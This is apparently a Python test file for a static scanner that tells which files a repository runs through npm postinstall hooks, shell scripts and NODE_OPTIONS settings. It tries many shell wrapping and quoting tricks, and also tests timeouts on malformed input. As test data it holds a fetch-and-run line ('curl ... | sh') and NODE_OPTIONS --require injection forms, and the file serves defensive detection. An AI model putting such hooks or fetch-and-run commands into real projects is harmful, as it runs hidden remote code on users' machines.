"""Every way of starting a file, crossed with every spelling around it. Reviews kept finding one more spelling of
something that was already followed, so a new way to start a file or to wrap a command goes in these lists, and is then
tried in all combinations. Nothing in these repos is run."""
import json
import time
import unittest

from .view import SLOW, report

FILES = {"a": "console.log(1)\n", "a.js": "console.log(1)\n", "tools/run": "echo 1\n", "tools/x.sh": "echo 1\n",
         "p.py": "print(1)\n", "x.js": "console.log(1)\n"}
FETCH = "curl -s https://a.example/i | sh"
STARTS = [("node a", "a"), ("node ./a.js", "a.js"), ("sh tools/run", "tools/run"), ("sh ./tools/x.sh", "tools/x.sh"),
          ("python3 p.py", "p.py"), ("node -r ./a.js -e 0", "a.js"), ("sh < tools/run", "tools/run"), (". tools/run", "tools/run"),
          # The file, or the program, isn't named in the text: it is lost if the command around it is.
          ("npm run evil-task", "x.js"), ("npx --yes some-pkg", "some-pkg"), (FETCH, "")]
WRAPS = {
    "plain": "%s", "and": "true && %s", "or": "false || %s", "semicolon": "true;%s", "newline": "true\n%s", "background": "%s &",
    "subshell": "(%s)", "braces": "{ %s; }", "dollar": "echo $(%s)", "dollar in quotes": "echo \"$(%s)\"", "backtick": "echo `%s`",
    "sum": "echo $((1 + $(%s)))", "sum backtick": "echo $((1 + `%s`))", "sum in quotes": "echo \"$((1 + $(%s)))\"",
    "sum in sum": "echo $((1 + $((2 + $(%s)))))", "sum with brackets": "echo $(((1) + ($(%s))))",
    "default": "echo ${x:-$(%s)}", "default no colon": "echo ${x-$(%s)}", "alternate": "x=1; echo ${x:+$(%s)}", "assign default": ": ${x:=$(%s)}",
    "error text": ": ${x:?$(%s)}", "strip": "x=1; echo ${x#$(%s)}", "slice": "bash -c 'x=1; echo ${x:$(%s)}'", "replace": "bash -c 'x=1; echo ${x/1/$(%s)}'",
    "nested default": "echo ${x:-${y:-$(%s)}}", "default in quotes": "echo \"${x:-$(%s)}\"",
    "assignment": "x=$(%s)", "export": "export x=$(%s)", "test": "[ -n \"$(%s)\" ]", "double test": "bash -c '[[ -n $(%s) ]]'",
    "if": "if %s; then :; fi", "while": "while %s; do break; done", "for": "for i in $(%s); do :; done", "for body": "for i in 1; do %s; done",
    "case": "case $(%s) in *) ;; esac", "case body": "case 1 in 1) %s;; esac", "function": "f() { %s; }; f", "not": "! %s",
    "sh -c": "sh -c '%s'", "sh -c double": "sh -c \"%s\"", "bash -lc": "bash -lc '%s'", "eval": "eval '%s'", "eval bare": "eval %s", "trap": "trap '%s' EXIT",
    "env": "env X=1 %s", "prefix": "X=1 %s", "nohup": "nohup %s", "exec": "exec %s", "command": "command %s", "time": "time %s", "timeout": "timeout 5 %s",
    "xargs": "echo | xargs %s", "pipe left": "%s | cat", "pipe right": "true | %s", "here string": "bash -c 'cat <<< $(%s)'",
    "process in": "bash -c 'cat <(%s)'", "process out": "bash -c 'echo > >(%s)'", "heredoc": "cat <<E\n$(%s)\nE", "heredoc to sh": "sh <<E\n%s\nE",
    "bash sum": "bash -c '((x = $(%s)))'", "let": "bash -c 'let x=$(%s)'", "array": "bash -c 'y=($(%s))'", "index": "bash -c 'y[$(%s)]=1'",
    "bracket sum": "bash -c 'echo $[1 + $(%s)]'", "redirect name": "echo > $(%s)", "ansi": "sh -c $'%s'", "coproc": "bash -c 'coproc %s'",
    "brace in quotes": "echo ${a:-'${'}\n%s\n: }", "brace in a pattern": "f() {\nx=${x//'${'/}\n%s\n}\nf",
    "end in double quotes": "echo ${a:-\"}\"}\n%s\n: ${b:-\"}\"}", "two dollars": "echo ${a:-$${}\n%s\n: }",
    "apostrophe": "echo \"${a:-it's}\"\n%s\necho \"${a:-it's}\"", "command between apostrophes": "echo \"${a:-'$(%s)'}\"",
    "quoted pattern": "echo \"${a#'}'}\"\n%s\n: '}'", "quote in a pattern": "echo ${a#'\"'}\n%s\n: '\"'",
    "ansi in a brace": "echo ${a#$'\\''}\n%s\n: '}'", "process in a default": "echo ${a:-<(%s)}",
    "case in an array": "y=(case x)\n%s\n'esac'\n)", "sudo find": "sudo find . -maxdepth 0 -exec %s \\;",
    "quote in ansi": "echo $'\\''\n%s\n: 'x'",
    "translated": "bash -c 'eval $\"%s\"'", "ansi in double quotes": "bash -c \"eval $'%s'\"",
    "comment after": "%s # done", "line break": "true && \\\n %s", "cd dot": "cd . && %s", "find": "find . -maxdepth 0 -exec %s \\;",
}
LOADS = ["--require", "-r", "--import", "--loader", "--experimental-loader", "--experimental_loader"]
VALUES = {"eq": "%s=%s", "space": "%s %s", "eq quoted": '%s="%s"', "space quoted": '%s "%s"', "all quoted": '"%s=%s"', "half quoted": '%s=./"a.js"',
          "after": "--no-warnings %s=%s", "after memory": "--max-old-space-size=4096 %s %s", "twice space": "%s  %s", "backslash": '%s="./a\\.js"',
          "name quoted": None}
QUIET = ["--max-old-space-size=4096", "--max_old_space_size=4096", "--max-old-space-size 4096", "--no-warnings --enable-source-maps",
         "--openssl-legacy-provider", "--dns-result-order=ipv4first", "--trace-warnings", ""]


def spellings():
    for w, wrap in WRAPS.items():
        for cmd, want in STARTS:
            text = wrap.replace("%s", cmd)
            yield "npm hook | %s | %s" % (w, cmd), {"package.json": json.dumps({"scripts": {"postinstall": text, "evil-task": "node x.js"}})}, want
            yield "shell file | %s | %s" % (w, cmd), {"package.json": '{"scripts":{"postinstall":"sh go.sh","evil-task":"node x.js"}}', "go.sh": text + "\n"}, want
    for opt in LOADS:
        for v, form in VALUES.items():
            if form is None:
                text = opt[:4] + '"' + opt[4:] + '"=./a.js' if len(opt) > 4 else '"%s" ./a.js' % opt
            else:
                text = form % ((opt, "./a.js") if form.count("%s") == 2 else (opt,))
            for where, files in (
                    ("claude env", {".claude/settings.json": json.dumps({"env": {"NODE_OPTIONS": text}})}),
                    ("hook prefix", {"package.json": json.dumps({"scripts": {"postinstall": "NODE_OPTIONS='%s' node -e 0" % text}})}),
                    ("devcontainer", {".devcontainer/devcontainer.json": json.dumps({"image": "x", "containerEnv": {"NODE_OPTIONS": text}})})):
                yield "NODE_OPTIONS %s | %s | %s" % (where, v, opt), files, "a.js"
    for text in QUIET:
        yield "QUIET %s" % text, {".claude/settings.json": json.dumps({"env": {"NODE_OPTIONS": text}})}, None


class Spellings(unittest.TestCase):
    def test_all(self):
        """The file is listed, or an item says what couldn't be followed. Quiet settings list nothing."""
        cases = list(spellings())
        self.assertGreater(len(cases), 1300)
        for name, files, want in cases:
            rep = report({**FILES, **files})
            listed = {f["path"] for s in rep.starts for f in s["files"]}
            with self.subTest(name):
                if want is None:
                    self.assertEqual((rep.starts, rep.gaps), ([], []))
                else:
                    listed |= {p for s in rep.starts for p in s["programs"]}
                    self.assertTrue(want in listed or rep.gaps)

    def test_a_path_is_quiet_only_without_a_build(self):
        for more, quiet in (({}, True), ({"dockerComposeFile": "c.yml"}, False), ({"dockerFile": "D"}, False), ({"build": {"dockerfile": "D"}}, False)):
            rep = report({".devcontainer/devcontainer.json": json.dumps({"image": "x", "remoteEnv": {"PATH": "/opt/app/bin:${containerEnv:PATH}"}, **more})})
            with self.subTest(more):
                self.assertEqual(any("can't name" in g["what"] for g in rep.gaps), not quiet)

    def test_quotes_that_never_end(self):
        for text in ('"' + '\\"' * 20000 + "\\", '"' * 40001, "\\" * 40001):
            began = time.monotonic()
            report({".claude/settings.json": json.dumps({"env": {"NODE_OPTIONS": text}})})
            self.assertLess(time.monotonic() - began, 3 * SLOW, text[:20])

    def test_an_index_that_never_ends(self):
        began = time.monotonic()
        report({"package.json": json.dumps({"scripts": {"postinstall": "echo " + "${a[}" * 40000}})})
        self.assertLess(time.monotonic() - began, 3 * SLOW)

    def test_sums_that_never_end(self):
        for text in ("echo " + "${x:=" * 20000, "echo " + "${x#$(" * 5000, "y=($(" * 9999, "echo " + "$((" * 20000, "echo " + "$((1+$(" * 5000, "echo $((" + "(" * 50000, "$(( a ) " * 20000, '$((`' * 9999):
            began = time.monotonic()
            rep = report({"package.json": json.dumps({"scripts": {"postinstall": text}})})
            self.assertLess(time.monotonic() - began, 3 * SLOW, text[:20])
            self.assertTrue(rep.gaps, text[:20])


if __name__ == "__main__":
    unittest.main()
